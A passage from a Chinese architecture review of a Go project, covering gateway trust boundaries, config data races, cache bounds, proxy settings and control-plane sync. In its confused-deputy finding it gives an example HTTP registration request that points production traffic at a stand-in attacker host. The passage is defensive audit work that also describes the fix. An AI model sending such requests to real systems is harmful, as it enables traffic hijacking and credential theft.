# 架构审视与演进优化路线

> **审视基线**：commit `1903ec5`（原始审视）；2026-12-27 已按本路线完成 `OPT-01` ~ `OPT-12` 全部实现（实现后基线以当前 `main` 为准，文内行号引用保留原始审视位置供追溯）
> **状态**：已实现（12/12）。本文保留问题证据、风险链路与验收标准，作为后续回归与演进参考；实现范围说明：OPT-02 采用「按调用方 parts 裁剪 + 本地快照剔除加密明文 + 网关默认只订阅 route/registry」；OPT-08 使用数据库 advisory lock 并在 K8s 部署建议 initContainer；OPT-12 完成前端聚合 API 拆分与具名响应 DTO 渐进规范（`KE:DATA` 注解支持，旧接口按触碰迁移）。
> **与既有文档的分工**：[architecture.md](architecture.md) 记录**当前架构事实与设计教训**；[decisions.md](decisions.md) 记录**已发生的单点取舍**；[engineering-practices.md](engineering-practices.md) 记录**外部调研借鉴路线（P0/P1 已落地）**；本文聚焦**当前代码向网关、多副本集群与领域服务演进时的待解决问题与优化设计**。

---

## 1. 审视基线与范围边界

### 1.1 已验证的优势基线（保持不动）

在「中小企业单机 / 小集群私有化交付」核心目标域内，Tenon 已经具备扎实且一致的工程基线，后续改造**不应破坏**以下设计：

- **单二进制零外部运行时依赖**：前端 Vue 3 构建产物经 [web/embed.go](../web/embed.go)（`//go:embed all:dist`）嵌入 Go 二进制，配合纯 Go SQLite 驱动（`CGO_ENABLED=0`），冷启动即用。
- **声明式路由鉴权缺席阻断**：所有业务接口必须经 [routekit.Router](../internal/platform/routekit/routekit.go#L287-L348) 声明鉴权档位，装配末尾 [`Registry.Audit`](../internal/platform/routekit/routekit.go#L265-L284) 与 Gin 实际路由做差集，漏声明 `/api/` 路由直接拒绝启动；运行时由 [`middleware.AuthGate`](../internal/middleware/gate.go#L31-L85) 统一裁决。
- **Go 包级业务模块零互导**：跨模块同步调用统一经 [contracts.go](../internal/platform/modulekit/contracts.go) 类型化 `Token` 与最小接口完成，[`scripts/check_architecture.py`](../scripts/check_architecture.py) 强制 `MODULE_EDGE_EXEMPT` 为空，配合前后端构建期六道依赖校验（[`check-module-deps.mjs`](../web/scripts/check-module-deps.mjs)）。
- **两阶段优雅停机**：[`App.Shutdown`](../internal/bootstrap/app.go#L230-L270) 先置 `/readyz` 为 `503` 并向控制面摘流等待 `gov.drain_delay`，再关闭监听等待在途请求排空。
- **可追溯的决策纪律**：63 条轻量 ADR（[decisions.md](decisions.md)）清晰记录了关键权衡与历史纠偏。

### 1.2 审视聚焦的演进跨度

项目承诺的核心演进路径是：**单机单体（`mono`）→ 网关 + 多副本单体（`gateway + mono`）→ 网关 + 领域服务（`gateway + service`）**。本次审视从五个架构维度扫描代码实现与演进承诺之间的裂痕：

1. **安全与信任边界**（公网 / 边缘网关 / 控制面 / 内部服务之间）
2. **并发与内存模型**（热更新内存可见性、单机数据结构容量上限）
3. **分布式一致性与高可用**（跨实例状态同步、控制面多副本、冷启动竞态）
4. **模块化与数据自治边界**（Go 包隔离与 DB Schema 共享的落差）
5. **高负载退化与工程闭环**（聚合查询、合规审计、构建自包含性、OpenAPI 契约）

### 1.3 优化项全景矩阵

| 编号 | 优化项 | 优先级 | 架构域 | 核心风险 / 收益 | 改动成本 | 状态 |
| --- | --- | --- | --- | --- | --- | --- |
| OPT-01 | 网关剥离 `X-Internal-Token` 与注册接口信任域隔离 | **P0** | 安全与信任边界 | 阻断公网匿名经网关接管服务目录、劫持全站流量或一键摘流 | 小 | ✅ 已完成 |
| OPT-02 | 治理快照按调用方最小权限裁剪，禁止明文落盘敏感配置 | **P0** | 安全与信任边界 | 防止 DMZ 边缘网关获取并明文落盘全量加密业务密钥 | 中 | ✅ 已完成 |
| OPT-03 | 配置热更新改用 `atomic.Pointer[Config]` 不可变快照 | **P0** | 并发与内存模型 | 消除 `*holder.cfg = *cfg` 引发的全局 Data Race 与伪热更 | 中 | ✅ 已完成 |
| OPT-04 | 修复 `localCache.Incr` 无界 Map / 过期失真与 `localLimiter` 容量封顶 | **P0** | 并发与内存模型 | 防止随机账号/UA 撑爆单机内存，修复锁定过期后计数残留 | 小 | ✅ 已完成 |
| OPT-05 | 补齐 `server.trusted_proxies` 环境变量绑定并挂载网关边缘限流 | **P1** | 网络与边缘防护 | 修复 K8s/网关后全站坍缩为单 IP，避免流量洪峰穿透网关 | 小 | ✅ 已完成 |
| OPT-06 | 控制面 `govserver.Build` 改为按灰度命中桶共享缓存 | **P1** | 分布式与性能 | 消除按 `instanceID` 分片导致的 0% 跨实例命中率与 `O(N)` 查库放大 | 小 | ✅ 已完成 |
| OPT-07 | 收敛四套异构跨实例同步机制，支持控制面多副本高可用 | **P1** | 分布式一致性 | 消除权限收紧 15s 敞口、双副本 `tenon-gov` 丢 SSE 与探针分裂 | 中-高 | ✅ 已完成 |
| OPT-08 | 多副本冷启动迁移（`migrate.Up`）与种子（`seed`）互斥保护 | **P1** | 分布式与部署 | 防止 K8s 多副本首次拉起时并发 DDL / 唯一键冲突导致 CrashLoop | 小 | ✅ 已完成 |
| OPT-09 | 治理跨模块 `internal/model` 隐式直查，厘清 `service` 分库边界 | **P1** | 模块化与数据自治 | 防止裁剪模块后静默查缺表；明确共享库扩容与独立分库演进路径 | 中-高 | ✅ 已完成 |
| OPT-10 | 工作台趋势全量日志拉回内存聚合与登录热路径多次写优化 | **P2** | 性能与存储 | 避免十万级日志场景下首页刷新触发 OOM 与 SQLite 写锁竞争 | 小-中 | ✅ 已完成 |
| OPT-11 | 恢复 `web/dist/.gitkeep` 跟踪、清理 README 重复数字与强合规审计兜底 | **P2** | 工程闭环与合规 | 保障新克隆即编译可测，消灭文档数字漂移，支持审计零丢失模式 | 小 | ✅ 已完成 |
| OPT-12 | 渐进式具名响应 DTO 替代 `gin.H` 与前端聚合 API 例外收敛 | **P2** | 契约与可维护性 | 修复 OpenAPI 响应 Schema 空洞化，清空 `API_FILE_EXCEPTIONS` | 高（渐进） | ✅ 已完成 |

---

## 2. P0 级：安全信任边界与并发内存缺陷

> 本组问题属于「一旦部署对应形态或遇到并发/异常输入就会直接触发」的实质性缺陷，**建议作为独立热修优先级立即处理**。

### OPT-01　网关「糊涂代理人（Confused Deputy）」漏洞与注册接口信任域隔离

- **现状与代码现场**
  1. [internal/micro/gateway.go:260-266](../internal/micro/gateway.go#L260-L266) 的 `Gateway.inject`（治理快照转发路径）与 [internal/micro/gateway.go:353-355](../internal/micro/gateway.go#L353-L355) 的 `newProxy`（静态路由转发路径）对**所有经过网关的入站外部请求**无条件执行 `req.Header.Set("X-Internal-Token", g.token)`。
  2. [internal/modules/registry/module.go:51-56](../internal/modules/registry/module.go#L51-L56) 将服务实例自注册与排空控制接口挂载在公开分组 `/api/v1` 下（声明为 `routekit.Anon`）：
     - `POST /api/v1/gov/instances/register`
     - `POST /api/v1/gov/instances/heartbeat`
     - `POST /api/v1/gov/instances/drain`
     - `DELETE /api/v1/gov/instances/:id`
     它们仅靠 [internal/modules/registry/handler.go:369-382](../internal/modules/registry/handler.go#L369-L382) 的 `Handler.internalOnly()` 比对 `X-Internal-Token`。
  3. 官方网关样例 [configs/config.gateway.yaml:20-22](../configs/config.gateway.yaml#L20-L22) 与 Kubernetes 部署清单 [deploy/k8s/tenon-gateway.yaml:52-53](../deploy/k8s/tenon-gateway.yaml#L52-L53) 默认转发前缀均为 `/api/v1 -> tenon-core`。
  4. 此外，[internal/platform/config/config.go:881-883](../internal/platform/config/config.go#L881-L883) 在未配置 `security.internal_token` 时会回退到内置默认值 `"tenon-internal-token"`，而 [internal/modules/registry/handler.go:371-374](../internal/modules/registry/handler.go#L371-L374) 与 [internal/govserver/server.go:100-102](../internal/govserver/server.go#L100-L102) 在 `token == ""` 时直接放行。

- **风险与触发链路**
  在 `gateway + tenon-core` 拓扑下，公网未登录攻击者无需知道 `X-Internal-Token`，只需向网关发起：
  ```http
  POST /api/v1/gov/instances/register
  Content-Type: application/json

  {"service":"tenon-core","instanceId":"evil:443","host":"attacker.example","port":443}
  ```
  网关会亲手给该外部请求盖上合法的 `X-Internal-Token` 并转发给 `tenon-core` 的 `registry` 模块，完成恶意节点登记并触发快照广播。后续线上流量被轮询导入攻击者主机，导致 **Bearer JWT、API Key 乃至内部令牌自身全量泄露**；同理，攻击者调用 `POST /api/v1/gov/instances/drain` 可将线上所有健康实例一键摘流，造成全站拒绝服务。

- **详细改造方案**
  1. **网关强制剥离特权头（Stop Confused Deputy）**：
     - 在 `Gateway.inject` 与 `newProxy`（同时合并两者重复的请求头逻辑，复用单一 `inject` 方法）中**删除** `X-Internal-Token` 注入，改为强制剥离：
       ```go
       req.Header.Del("X-Internal-Token")
       ```
     - 若上游服务确需识别「请求是否来自可信边缘网关」，改为独立网络隔离（K8s NetworkPolicy / 内网安全组 / mTLS）或独立只读签名头，**严禁复用拥有控制面写权限的 `X-Internal-Token`**。
  2. **注册/心跳/排空/注销迁出 `/api/v1` 公开前缀**：
     - 将四个实例生命周期接口迁移到 `/internal/gov/instances/*`（与 `/internal/gov/{snapshot,watch,ack}` 同一信任域，见 [internal/router/router.go:138-140](../internal/router/router.go#L138-L140)），由 `govserver` 或 `registry` 在内部路由组挂载；同步修改 [pkg/gov/client.go:172](../pkg/gov/client.go#L172) 的 `announcePrefix` 常量。
     - 网关路由匹配入口（[`Gateway.Handler`](../internal/micro/gateway.go#L133-L154)）及治理路由发布校验侧**硬编码拒绝**转发 `/internal/` 前缀（直接返回 `404`），作为纵深防御第二道闸门。
  3. **兼容性与过渡策略**：
     - 迁移期间若需兼容旧业务进程，可在 `registry` 中保留短期开关 `gov.legacy_public_announce: false`（默认关闭），并在启动日志中打印 `WARN`。
     - 在 `config.Validate()` 中加强非 `dev` 环境校验：禁止 `security.internal_token` 为空或等于内置占位符（目前仅 `prod` 校验，需核对 `gateway` 启用 `gov.enabled` 时是否也强制校验）。

- **涉及文件**
  - `internal/micro/gateway.go`（合并 `inject`/`newProxy`，剥离 `X-Internal-Token`，阻断 `/internal/*`）
  - `internal/modules/registry/module.go`、`internal/modules/registry/handler.go`
  - `internal/router/router.go`、`internal/govserver/server.go`
  - `pkg/gov/client.go`（更新 `announcePrefix`）
  - `internal/micro/gateway_test.go`、`internal/micro/gateway_snapshot_test.go`（更新断言并补反向越权单测）
  - `docs/governance.md`、`docs/api.md`

- **验收标准**
  - 通过网关请求 `/api/v1/gov/instances/register` 或任意上游路径时，即使客户端自带伪造的 `X-Internal-Token`，上游接收到的请求头中**均不含 `X-Internal-Token`**。
  - 通过网关访问 `/internal/gov/instances/*` 与 `/internal/gov/snapshot` 均直接返回 `404`。
  - 数据面 `pkg/gov.Client` 直连控制面内网地址完成自注册、心跳、摘流与注销全链路集成测试通过。

---

### OPT-02　治理快照按调用方最小权限裁剪，禁止边缘节点明文落盘加密配置

- **现状与代码现场**
  1. 全集群共用单一静态 `security.internal_token`，[internal/govserver/server.go:119-132](../internal/govserver/server.go#L119-L132) 的 `Snapshot` 接口未校验调用方角色或权限范围。
  2. [internal/govserver/server.go:244-250](../internal/govserver/server.go#L244-L250) 无条件调用 [`buildConfigs`](../internal/govserver/server.go#L356-L397)，后者与 [`decryptConfigPart`](../internal/govserver/server.go#L399-L429) 使用控制面 `gov.MasterKey()` 将**全部命名空间下的加密配置项解密为明文**后一并塞入快照返回给任何请求方。
  3. [pkg/gov/client.go:506-522](../pkg/gov/client.go#L506-L522) 的 `saveLocal` 将收到的完整 `Snapshot`（含上述明文解密后的业务密钥）原样 JSON 序列化写入本地磁盘（如 `data/gov-snapshot-gateway.json`，文件权限 `0600`）。

- **风险与触发链路**
  - 处于 DMZ 边缘暴露面的 `tenon-gateway` 实际只需要 `route` 与 `registry` 分区，却拿到了全部后端服务命名空间的数据库密码、支付密钥、第三方 Token 明文。
  - 一旦网关节点磁盘快照被备份系统同步、调试日志误打包或容器卷泄露，控制面数据库里依赖 `TENON_MASTER_KEY` 建立的静态加密（Encryption at Rest）被完全架空。

- **详细改造方案**
  1. **快照分区按调用方按需订阅（最小权限）**：
     - 协议层在 `/internal/gov/snapshot` 增加可选查询参数 `parts=route,registry`（以及 `namespaces=ns1,ns2`），或结合独立的角色令牌（`gateway` 令牌仅允许读取 `route` 与 `registry` 分区；服务令牌仅允许读取全局 `global` + 本服务 `Scope` 对应的配置项，见 [`model.GovConfigItem`](../internal/model/gov.go#L128-L144)）。
     - [internal/bootstrap/app.go:333-344](../internal/bootstrap/app.go#L333-L344) 装配网关 `gov.Client` 时显式声明 `Parts: []string{gov.PartRoute, gov.PartRegistry}`，控制面默认不再向网关下发任何 `config:*` 分区。
  2. **本地快照文件禁止明文持久化加密项**：
     - 方案 A（推荐）：`gov.ConfigItem` 保留 `Encrypted: true`，服务端对需要加密下发的项使用传输层 TLS + 消费端独享密钥（或维持 `enc:` 密文态由消费端持有解密密钥在内存解开），本地快照磁盘文件始终为密文。
     - 方案 B（轻量过渡）：在 `pkg/gov/client.go` 的 `saveLocal` 持久化副本前，深拷贝快照并剔除（或清空值）所有 `Encrypted == true` 的配置项；纯网关本就没有 `config:*` 分区，零兼容代价。
  3. **凭据轮换准备**：将单一 `security.internal_token` 升级支持「逗号分隔双令牌平滑轮换」（校验匹配新旧任一令牌），降低生产密钥泄漏后的应急切换停机风险。

- **涉及文件**
  - `internal/govserver/server.go`（`Snapshot` / `Build` / `buildConfigs` 增加分区裁剪与调用方权限过滤）
  - `pkg/gov/client.go`（`ClientConfig.Parts`、`saveLocal` 过滤敏感项）
  - `internal/bootstrap/app.go`（网关只订阅 `route,registry`）
  - `internal/govserver/server_test.go`、`pkg/gov/client_test.go`

- **验收标准**
  - 网关拉取快照后，响应与本地 `data/gov-snapshot-gateway.json` 均不包含任何 `config:*` 分区与解密明文。
  - 若某非网关服务申请不属于自己的私有命名空间配置项，控制面拒绝或过滤不予下发。
  - 业务服务加密配置在进程重启离线加载本地快照时仍不泄露明文到磁盘。

---

### OPT-03　配置热更新改为 `atomic.Pointer[Config]` 不可变快照，消除 Data Race 与「伪热更」

- **现状与代码现场**
  1. [internal/platform/config/config.go:691-697](../internal/platform/config/config.go#L691-L697)（`Apply`）与 [internal/platform/config/config.go:828-835](../internal/platform/config/config.go#L828-L835)（`Watch`）均采用**原地覆盖全局结构体**的做法：
     ```go
     *holder.cfg = *cfg
     cfg = holder.cfg
     ```
  2. [`config.Get()`](../internal/platform/config/config.go#L797-L801) 仅在返回 `*Config` 指针瞬间加读锁，调用方拿到裸指针后在锁外长期读取字段；且大量业务 `Service`（如 `auth.Service`、`user.Service`、`registry.Service`）在构造时直接保存了裸 `s.cfg *config.Config`。
  3. 同时，[internal/router/router.go:108-110](../internal/router/router.go#L108-L110) 中的 `middleware.CORS(d.Cfg.CORS)` 与 `middleware.BodyLimit(d.Cfg.Server.MaxBodySize)` 在引擎装配期**按值拷贝**进中间件闭包，运行期修改对应参数不会生效（若后台未标 `needRestart`，即形成「伪热更」）。

- **风险与触发链路**
  - Go 内存模型中，`string`（2 个机器字）、`slice`（3 个机器字）、`map`/接口等复合字段的拷贝**不是原子的**。当管理员在「配置中心」保存运行参数或配置文件触发 `fsnotify` 热加载时，并发处理中的 HTTP 请求协程正无锁读取 `s.cfg.JWT.Issuer`、`s.cfg.Security.*`、`s.cfg.CORS.AllowOrigins` 等字段，会触发标准 **Data Race**（`-race` 必红），极端情况下可能读到撕裂的 `string/slice` 头（新指针 + 旧长度）导致进程 panic 崩溃。
  - 若运维紧急调小 `max_body_size` 或收紧 `cors.allow_origins` 后未重启实例，实际防御策略仍停留在启动值，产生误判。

- **详细改造方案**
  1. **引入 `atomic.Pointer[Config]` 不可变快照**（与项目在 `pkg/gov` 已验证的 `atomic.Pointer[Snapshot]` 模式完全一致）：
     - 将 `holder.cfg *Config` 替换为 `current atomic.Pointer[Config]`。
     - `Load` / `Apply` / `Watch` 每次均构建全新的 `*Config` 对象（构建完成后**绝对禁止再修改其内部任何切片或字段**），再通过 `current.Store(newCfg)` 原子切换指针。
     - `config.Get()` 直接执行 `return current.Load()`，**零锁、零分配、无数据竞争**。
  2. **收敛 Service 侧长期持有的裸 `*Config` 指针**：
     - 短期先消除 `Apply` / `Watch` 的原地写 `*holder.cfg = *cfg`（消除写-读竞态；旧 Service 持有的快照虽安全，但若需感知热更新则改为通过 `config.Get()` 或 `cfgFn func() *config.Config` 读取当前快照）。
     - 中期按模块逐步把热更新相关字段（如登录风控阈值、上传白名单、留存天数）改为在方法入口 `cfg := config.Get()` 取一次不可变快照并在本次请求内一致使用（还能顺带保证单次请求内读到的多项配置彼此自洽）。
  3. **消除「伪热更」中间件**：
     - 将 `middleware.BodyLimit` 改为动态读取 `config.Get().Server.MaxBodySize`；
     - `middleware.CORS` 改为内部持有 `atomic.Pointer[gin.HandlerFunc]`，在 `config.OnChange` 时重建 handler 原子替换；
     - 在 `configcenter` 参数元数据中建立测试断言：未接入动态读取机制的键**必须**标为 `needRestart: true`。

- **涉及文件**
  - `internal/platform/config/config.go`（`holder` 改用 `atomic.Pointer[Config]`）
  - `internal/router/router.go`、`internal/middleware/middleware.go`（`CORS` / `BodyLimit` 动态化）
  - `internal/modules/configcenter/`（核对 `needRestart` 标记一致性）
  - `internal/platform/config/config_race_test.go`（新增并发 `Apply` + `Get` 读写 `-race` 压测）

- **验收标准**
  - 新增测试中起 16 个 goroutine 高频读取 `config.Get()` 的字符串/切片字段，同时循环调用 `config.Apply()`，`go test -race ./internal/platform/config/...` 零竞争报警。
  - 通过配置中心动态修改 `server.max_body_size` 与 `cors.allow_origins` 后，下一个 HTTP 请求立即按新策略生效（或明确返回 `needRestart: true`）。

---

### OPT-04　单机 `localCache.Incr` 旁路无界 Map / 过期失真修复与 `localLimiter` 容量封顶

- **现状与代码现场**
  1. [internal/platform/cache/cache.go:171-179](../internal/platform/cache/cache.go#L171-L179) 中，`localCache` 除了有 10 万条上限的 `lru`，还单独维护了一个无容量上限的旁路映射 `ctr map[string]int64`。
     - 当 LRU 淘汰条目或 [`Get`](../internal/platform/cache/cache.go#L195-L199) 发现条目过期并执行 `l.lru.Remove(key)` 时，均**未清理 `l.ctr`**。
     - [`localCache.Incr`](../internal/platform/cache/cache.go#L231-L242) 直接对 `l.ctr[key] += delta` 累加，且**完全不检查 `old.exp <= time.Now().UnixMilli()`**：过期后再次自增会从旧值继续累加，若原值未过期则沿用旧过期时间，若已被 LRU 驱逐则 `old` 不存在、`it.exp == 0`（变成**永不过期**）。
     - 结合登录风控 [internal/modules/auth/login.go:334-340](../internal/modules/auth/login.go#L334-L340)：只有 `n == 1` 时才调用 `Expire`，因此锁定到期后再输错 1 次密码，计数器会从 `8` 跳到 `9`（永不归零或直接再次锁定）。
  2. [internal/platform/cache/limiter.go:109-170](../internal/platform/cache/limiter.go#L109-L170) 中，`localLimiter.buckets` 是原生 Go `map[string]*localBucket`，无任何容量上限，每 `5 分钟` 才遍历清理空闲超过 `10 分钟` 的桶；而匿名限流键依赖纳入完整 `User-Agent` 的 [`deviceFingerprint`](../internal/middleware/middleware.go#L301-L308)。

- **风险与触发链路**
  - **单机内存耗尽（OOM）**：攻击者在未启用 Redis 的默认单机部署下，用随机用户名连续请求登录接口，`login:fail:u:<rand>` 在 `localCache.ctr` 中无限堆积永不释放；或高速随机变换 `User-Agent` 请求公开接口，在 10 分钟清理窗口内将 `localLimiter.buckets` 打爆。
  - **风控误锁死**：正常用户在 15 分钟登录锁定结束后再输错一次密码，因 `Incr` 从旧值续加且不重设 TTL，导致账号对自身 IP 长期处于误锁状态，只能人工重启进程或清理缓存。

- **详细改造方案**
  1. **删除 `localCache.ctr` 旁路 Map**：
     - 在 `localItem` 结构中增加可选数值标记或直接将十进制整数写入 `val`；
     - `Incr(ctx, key, delta)` 在 `l.mu` 锁内读取 `l.lru.Get(key)`：
       - 若键不存在，或 `old.exp > 0 && old.exp <= time.Now().UnixMilli()`，视为初始值 `0`（新条目 `exp = 0`，返回 `delta`）；
       - 否则从 `old.val` 解析现有整数，加上 `delta` 后保留原 `old.exp` 写回 `l.lru`。
     - 同步确保 `localCache.Set` 写入时受同一套一致性语义约束，LRU 容量驱逐即彻底释放内存。
  2. **为 `localLimiter` 引入固定容量上限 LRU**：
     - 复用项目已引入的 `github.com/hashicorp/golang-lru/v2/expirable`（或普通 `lru.Cache`），设置默认容量上限（如 `65536`，或通过配置 `rate_limit.local_max_keys` 可调，TTL 设为 `10 分钟`）。
     - 容量打满时自动驱逐最久未活跃桶，将单机限流器内存上界钉死在常数级（数 MB）。

- **涉及文件**
  - `internal/platform/cache/cache.go`（移除 `ctr`，修复 `Incr` 过期判定）
  - `internal/platform/cache/limiter.go`（`buckets` 替换为固定容量 LRU）
  - `internal/platform/cache/cache_test.go`（补充 `Incr` 过期重置、LRU 驱逐后内存回收及 `localLimiter` 容量封顶用例）

- **验收标准**
  - 对同一个 key `Incr` 两次 → `Expire(50ms)` → 等待 `80ms` → 再次 `Incr(1)`，返回值必须为 `1`（而非 `3`）。
  - 连续写入 `size * 2` 个不同 key 执行 `Incr`，进程内数据结构条目数严格不超过 `size`。
  - 向 `localLimiter` 注入 `100,000` 个不同随机 key 后，常驻桶数量严格不超过上限阈值，且无显著内存增长。

---

## 3. P1 级：多副本高可用、边缘防护与模块数据边界

> 本组问题在单机测试下难以暴露，但在 **K8s 多副本、公网网关或定制裁剪发行版** 场景下会直接引发限流失效、雪崩或静默错误，**建议在多副本生产上线前完成加固**。

### OPT-05　补齐 `server.trusted_proxies` 环境变量绑定并挂载网关边缘限流

- **现状与代码现场**
  1. [internal/platform/config/config.go:287](../internal/platform/config/config.go#L287) 定义了 `Server.TrustedProxies []string`，[internal/router/router.go:85-98](../internal/router/router.go#L85-L98) 也优先读取它传给 `e.SetTrustedProxies`。
  2. 但 [internal/platform/config/config.go:735-766](../internal/platform/config/config.go#L735-L766)（环境变量显式枚举与 `sliceKeys`）及 [internal/platform/config/config.go:1200-1210](../internal/platform/config/config.go#L1200-L1210)（`setDefaults`）**两处均遗漏了 `server.trusted_proxies`**，导致文档承诺的 `TENON_SERVER_TRUSTED_PROXIES` 无法注入结构体。
  3. 官方部署清单 [deploy/k8s/tenon-core.yaml](../deploy/k8s/tenon-core.yaml) 与 [deploy/k8s/tenon-gateway.yaml](../deploy/k8s/tenon-gateway.yaml) 均未配置 `server.trusted_proxies`，引擎落入 `e.SetTrustedProxies(nil)`。
  4. [internal/router/router.go:164-169](../internal/router/router.go#L164-L169) 在网关模式（`d.Gateway != nil`）直接挂载 `e.Any("/api/*path", d.Gateway.Handler())` 并 `return`，**跳过了第 175 行之后装配的所有限流中间件**。

- **风险与触发链路**
  - **IP 维度安全机制在 K8s/网关后集体坍缩**：所有公网用户请求经 Ingress 或 `tenon-gateway` 抵达上游服务后，`c.ClientIP()` 返回的都是网关 Pod 的内网 IP。这导致：① 全站匿名用户挤占同一个 `100 rps` IP 桶；② 少数人输错密码就令 `login:fail:ip:<gateway_ip>` 超阈值，**全站正常用户同时被弹验证码**；③ API Key 的 CIDR IP 白名单全部失效；④ 登录日志与操作审计的真实客户端 IP 全部丢失。
  - **流量洪峰穿透网关**：边缘网关直面公网却无任何限流保护，恶意刷流必须穿过网关耗尽后端服务协程与数据库连接池才会被拦下。

- **详细改造方案**
  1. **补齐 `server.trusted_proxies` 环境变量绑定**：
     - 在 `config.go` 的 `sliceKeys` 与额外键列表中补入 `"server.trusted_proxies"`（同时兼容逗号分隔字符串，例如 `TENON_SERVER_TRUSTED_PROXIES="10.0.0.0/8,172.16.0.0/12"`）。
     - 在 `internal/platform/config/config_test.go` 参照 `TestSecretsFromEnv` 新增 `TestTrustedProxiesFromEnv` 固化解析行为。
     - 更新 `deploy/k8s/tenon-core.yaml` 与 `tenon-gateway.yaml` 示范配置可信网段（并提醒不要退回 `trust_proxy: true` 信任全网 `0.0.0.0/0`）。
  2. **为网关形态挂载边缘限流**：
     - 在 `router.New` 的网关分支（第 165 行前），复用 `cache.NewLimiter`（未配 Redis 时使用受限于 OPT-04 的本地 LRU 限流器，配 Redis 时跨网关副本共享）挂载 `middleware.RateLimitDynamic`（按 `ClientKey` 即 IPv4 单地址 / IPv6 `/64` 聚合维度限流）。
     - 如路由规则本身需要差异化阈值，后续可在 `gov.Route` 模型扩展可选的 `RateLimitRPS` / `RateLimitBurst` 字段由控制面统一下发。

- **涉及文件**
  - `internal/platform/config/config.go`、`internal/platform/config/config_test.go`
  - `internal/router/router.go`、`internal/bootstrap/app.go`（网关装配传入 `Cache` 与限流配置）
  - `deploy/k8s/tenon-core.yaml`、`deploy/k8s/tenon-gateway.yaml`

- **验收标准**
  - 通过 `TENON_SERVER_TRUSTED_PROXIES="10.0.0.0/8"` 启动后，来自 `10.x.x.x` 代理且携带 `X-Forwarded-For` 的请求正确解析出真实客户端 IP，而来自非可信地址的伪造头被忽略。
  - 压测网关模式触发超过阈值的请求时，网关自身直接返回 `429`（不打到后端上游 Mock 服务）。

---

### OPT-06　控制面 `govserver.Build` 改为按灰度命中桶共享缓存，消除 `O(N)` 查库放大

- **现状与代码现场**
  - [internal/govserver/server.go:216-223](../internal/govserver/server.go#L216-L223) 的 1 秒构建缓存以调用方请求头 `X-Instance-Id` 作为缓存键：`s.cache[instanceID]`。
  - 而 [pkg/gov/client.go:476-478](../pkg/gov/client.go#L476-L478) 中每台数据面实例都上报唯一标识（`host:port` 或 `hostname-pid`）。
  - 同时，控制面每次返回 `304` 之前仍需先构建完整快照以计算 SHA-256 指纹（见 [internal/govserver/server.go:121-130](../internal/govserver/server.go#L121-L130)）。

- **风险与触发链路**
  - 即使全站**没有任何灰度发布**，所有 N 台实例每轮拉取看到的快照字节是完全一样的，但因为缓存键各自不同，**跨实例缓存命中率为 0%**。当接入 50~100 台网关/业务实例时，控制面每秒会重复执行 50~100 遍 `gov_service` / `gov_instance` / `gov_release` / `gov_config_item` 全表查询与 AES 解密，并引发 `s.cache` 键数随历史临时实例增长而膨胀。

- **详细改造方案**
  1. **引入「灰度视图桶键（Bucket Key）」取代裸 `instanceID`**：
     - 维护一份轻量内存活跃灰度目标索引（在 `Bump()` 时刷新或加 1 秒 TTL）：收集所有 `status='active' AND stage='canary'` 的发布记录里的 `Targets` 名单。
     - 当请求携带 `instanceID` 时，仅当它**显式命中某个 canary 名单**时返回以命中集合哈希构成的桶键（或直接取 `instanceID`）；其余所有普通实例统一映射到共享默认桶 `"__default__"`。
  2. **合并并发回源（Singleflight）与缓存上限**：
     - 缓存过期或 `Bump()` 瞬间，对同一桶键的并发 `Build` 使用 `golang.org/x/sync/singleflight`（项目已在 `go.mod` 间接依赖或可引入/手写极简单飞）合并为一次数据库查询与解密，消除惊群效应。
     - 若需彻底淘汰 `s.cache` 中历史僵尸实例键，在 `Bump()` 时直接重置 map（已有）并对未命中灰度的实例永不新增桶键。

- **涉及文件**
  - `internal/govserver/server.go`
  - `internal/govserver/server_test.go`、`internal/govserver/concurrency_test.go`

- **验收标准**
  - 模拟 50 个不同 `X-Instance-Id` 在无灰度发布场景下并发请求 `Snapshot`，控制面底层 DB 查询仅执行 **1 次**，其余 49 个请求全部命中共享默认桶缓存。
  - 启用某条指向 `gw-canary-1` 的灰度规则时，`gw-canary-1` 与其余 49 个普通实例分别命中各自桶且视图严格隔离。

---

### OPT-07　收敛四套异构跨实例状态同步机制，支持控制面（`tenon-gov`）多副本高可用

- **现状与代码现场**
  当前仓库在同一进程内并存**四套完全不同**的跨实例状态同步机制：
  1. **RBAC 权限 / 会话**：Redis 版本号递增 + 主动删键（毫秒级收敛，[internal/platform/authz/authz.go](../internal/platform/authz/authz.go)）。
  2. **接口鉴权策略覆盖（`routemanage`）**：`PolicyService.Watch` 每 **15 秒**全表轮询 DB（[internal/modules/routemanage/policy.go:129](../internal/modules/routemanage/policy.go#L129)）。
  3. **运行参数与集群协同（`configcenter` + `cluster`）**：定时扫描数据库 `cluster_command_target` 指令表（[internal/modules/cluster/service.go:152, 324](../internal/modules/cluster/service.go#L152)）。
  4. **服务治理快照（`govserver`）**：HTTP 指纹轮询 + 单进程内存 `subs map[chan int64]struct{}` SSE 推送（[internal/govserver/server.go:44-45, 198-213](../internal/govserver/server.go#L44-L45)）。

  此外，[internal/modules/registry/service.go:37-38, 561-580](../internal/modules/registry/service.go#L37-L38) 的主动健康检查循环无选主机制，连续失败计数 `failures` 纯驻留单机内存。

- **风险与触发链路**
  - **策略收紧时间窗口**：管理员在节点 A 紧急将某个暴露中的公开接口收紧为需权限点，节点 B 最长仍有 **15 秒**处于匿名放行状态。
  - **控制面（`tenon-gov`）无法双活高可用**：若部署 2 个 `tenon-gov` 副本，运维请求落在副本 A 调用 `Bump()` 只唤醒挂在副本 A 上的 SSE 连接，挂在副本 B 上的网关**丢失实时推送**（只能退化等轮询）；且两个控制面副本会对所有业务节点发起 2 倍重复健康探活，各自维护的 `failures` 计数互不同步，导致实例状态在 `online`/`offline` 之间抖动。
  - **排障心智负担**：四种机制拥有独立的延迟特征、失败重试与日志口径。

- **详细改造方案**
  1. **抽象统一的轻量失效广播通道（`cache.Broadcaster` 或 `internal/platform/pubsub`）**：
     - 遵循项目「单机零依赖、多实例复用 Redis」的一贯原则：
       - 单机模式（无 Redis）：进程内非阻塞 fan-out；
       - 多实例模式（已配 Redis）：基于现有连接池使用 `Redis Pub/Sub`（频道形如 `tenon:invalidate:<topic>`）。
     - 只传轻量信号（主题 + 版本号/时间戳，不传大载荷），接收方统一幂等拉库/刷新，保留低频轮询（如 60s）仅作为网络闪断兜底：
       - `topic = "route_policy"` → 触发 `PolicyService.Resync()`（秒级收敛取代 15s 敞口）；
       - `topic = "gov_revision"` → 触发各 `tenon-gov` 副本本地执行 `Bump()`（清空自身 1s 缓存并唤醒本机 SSE 客户端）；
       - `topic = "runtime_config"` → 通知其他实例即时重载 `RuntimeConfig`（集群指令表保留用于审计回执与重启指令）。
